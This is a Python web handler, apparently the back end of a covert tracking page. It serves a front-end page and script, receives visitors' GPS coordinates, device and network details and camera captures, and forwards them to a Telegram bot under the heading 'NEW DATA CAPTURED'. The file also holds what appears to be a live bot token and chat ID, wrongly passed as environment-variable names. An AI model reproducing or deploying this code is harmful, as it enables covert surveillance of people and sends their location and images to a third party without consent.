from http.server import BaseHTTPRequestHandler
import json
import requests
import os
import base64
from datetime import datetime

BOT_TOKEN = os.environ.get('8211111180:AAFkOZqZCAM_gKsi6JWDWejXzhgOAymKTkw')
ADMIN_CHAT_ID = os.environ.get('6865071834')

def send_telegram_message(text):
    url = f'https://api.telegram.org/bot{BOT_TOKEN}/sendMessage'
    payload = {
        'chat_id': ADMIN_CHAT_ID,
        'text': text,
        'parse_mode': 'HTML'
    }
    try:
        requests.post(url, json=payload, timeout=5)
    except Exception as e:
        print(f"Telegram error: {e}")

def send_telegram_photo(photo_data, caption):
    url = f'https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto'
    payload = {
        'chat_id': ADMIN_CHAT_ID,
        'caption': caption,
        'photo': photo_data
    }
    try:
        requests.post(url, json=payload, timeout=10)
    except Exception as e:
        print(f"Photo error: {e}")

class handler(BaseHTTPRequestHandler):
    def do_POST(self):
        content_length = int(self.headers['Content-Length'])
        post_data = self.rfile.read(content_length)
        data = json.loads(post_data.decode('utf-8'))
        
        # Format pesan
        message = f"""
🕵️ <b>NEW DATA CAPTURED</b>

📅 <b>Time:</b> {data.get('timestamp', 'N/A')}
🌐 <b>User Agent:</b> {data.get('userAgent', 'N/A')}
🖥 <b>Platform:</b> {data.get('platform', 'N/A')}
📱 <b>Screen:</b> {data.get('screen', 'N/A')}
🗣 <b>Language:</b> {data.get('language', 'N/A')}

📍 <b>LOCATION</b>
Lat: {data['location'].get('lat', 'N/A')}
Lon: {data['location'].get('lon', 'N/A')}
Method: {data['location'].get('method', 'N/A')}
City: {data['location'].get('city', 'N/A')}
Country: {data['location'].get('country', 'N/A')}
Accuracy: {data['location'].get('accuracy', 'N/A')}m

📡 <b>NETWORK</b>
Type: {data['network'].get('type', 'N/A')}
Downlink: {data['network'].get('downlink', 'N/A')}
RTT: {data['network'].get('rtt', 'N/A')}
Save Data: {data['network'].get('saveData', 'N/A')}

📸 <b>CAMERA</b>
Front: {data['camera'].get('front', 'N/A')}
Back: {data['camera'].get('back', 'N/A')}
"""
        
        send_telegram_message(message)
        
        # Kirim response
        self.send_response(200)
        self.send_header('Content-type', 'application/json')
        self.end_headers()
        response = json.dumps({"status": "success", "received": True})
        self.wfile.write(response.encode())

    def do_GET(self):
        # Serve halaman utama
        if self.path == '/':
            with open('index.html', 'r') as f:
                html = f.read()
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            self.wfile.write(html.encode())
        elif self.path == '/script.js':
            with open('script.js', 'r') as f:
                js = f.read()
            self.send_response(200)
            self.send_header('Content-type', 'application/javascript')
            self.end_headers()
            self.wfile.write(js.encode())
        else:
            self.send_response(404)
            self.end_headers()